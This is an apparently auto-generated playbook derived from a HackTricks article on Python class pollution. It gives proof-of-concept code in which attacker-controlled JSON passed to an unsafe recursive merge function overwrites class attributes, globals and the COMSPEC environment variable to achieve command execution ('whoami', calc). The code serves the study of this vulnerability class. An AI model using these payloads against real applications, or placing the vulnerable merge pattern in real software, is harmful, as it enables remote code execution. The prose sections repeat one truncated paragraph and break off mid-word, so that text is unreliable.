# Class Pollution (Python's Prototype Pollution)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5F2B781750130F44`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/python/class-pollution-pythons-prototype-pollution.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/python/class-pollution-pythons-prototype-pollution.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Check how is possible to pollute classes of objects with strings:

## Concept

Check how is possible to pollute classes of objects with strings:

## Objective

Reproduce the documented solution for Class Pollution (Python's Prototype Pollution) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Example
- Gadget Examples
- Gadget Examples (command 2)
- Gadget Examples (command 3)

## Tools

python, strings, file

## Phases

### analysis: Basic Example

Check how is possible to pollute classes of objects with strings:

```python
class Company: pass
class Developer(Company): pass
class Entity(Developer): pass

c = Company()
d = Developer()
e = Entity()

print(c) #
print(d) #
print(e) #

e.__class__.__qualname__ = 'Polluted_Entity'

print(e) #

e.__class__.__base__.__qualname__ = 'Polluted_Developer'
e.__class__.__base__.__base__.__qualname__ = 'Polluted_Company'

print(d) #
print(c) #
```

### analysis: Gadget Examples

Creating class property default value to RCE (subprocess) Polluting other classes and global vars through globals Arbitrary subprocess execution Overwritting kwdefaults kwdefaults is a special attribute of all functions, based on Python documentation, it is a “mapping of any default values for keyword-only parameters”. Polluting this attribute allows us to control the default values of keyword-only parameters of a function, these are the function’s parameters that come after \* or \*args. Overwr

```python
from os import popen
class Employee: pass # Creating an empty class
class HR(Employee): pass # Class inherits from Employee class
class Recruiter(HR): pass # Class inherits from HR class

class SystemAdmin(Employee): # Class inherits from Employee class
    def execute_command(self):
        command = self.custom_command if hasattr(self, 'custom_command') else 'echo Hello there'
        return f'[!] Executing: "{command}", output: "{popen(command).read().strip()}"'

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

USER_INPUT = {
    "__class__":{
        "__base__":{
            "__base__":{
                "custom_command": "whoami"
            }
        }
    }
}

recruiter_emp = Recruiter()
system_admin_emp = SystemAdmin()

print(system_admin_emp.execute_command())
#> [!] Executing: "echo Hello there", output: "Hello there"

# Create default value for Employee.custom_command
merge(USER_INPUT, recruiter_emp)

print(system_admin_emp.execute_command())
#> [!] Executing: "whoami", output: "abdulrah33m"
```

### analysis: Gadget Examples (command 2)

Creating class property default value to RCE (subprocess) Polluting other classes and global vars through globals Arbitrary subprocess execution Overwritting kwdefaults kwdefaults is a special attribute of all functions, based on Python documentation, it is a “mapping of any default values for keyword-only parameters”. Polluting this attribute allows us to control the default values of keyword-only parameters of a function, these are the function’s parameters that come after \* or \*args. Overwr

```python
def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class User:
    def __init__(self):
        pass

class NotAccessibleClass: pass

not_accessible_variable = 'Hello'

merge({'__class__':{'__init__':{'__globals__':{'not_accessible_variable':'Polluted variable','NotAccessibleClass':{'__qualname__':'PollutedClass'}}}}}, User())

print(not_accessible_variable) #> Polluted variable
print(NotAccessibleClass) #>
```

### analysis: Gadget Examples (command 3)

Creating class property default value to RCE (subprocess) Polluting other classes and global vars through globals Arbitrary subprocess execution Overwritting kwdefaults kwdefaults is a special attribute of all functions, based on Python documentation, it is a “mapping of any default values for keyword-only parameters”. Polluting this attribute allows us to control the default values of keyword-only parameters of a function, these are the function’s parameters that come after \* or \*args. Overwr

```python
import subprocess, json

class Employee:
    def __init__(self):
        pass

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

# Overwrite env var "COMSPEC" to execute a calc
USER_INPUT = json.loads('{"__init__":{"__globals__":{"subprocess":{"os":{"environ":{"COMSPEC":"cmd /c calc"}}}}}}') # attacker-controlled value

merge(USER_INPUT, Employee())

subprocess.Popen('whoami', shell=True) # Calc.exe will pop up
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/python/class-pollution-pythons-prototype-pollution.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/python/class-pollution-pythons-prototype-pollution.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
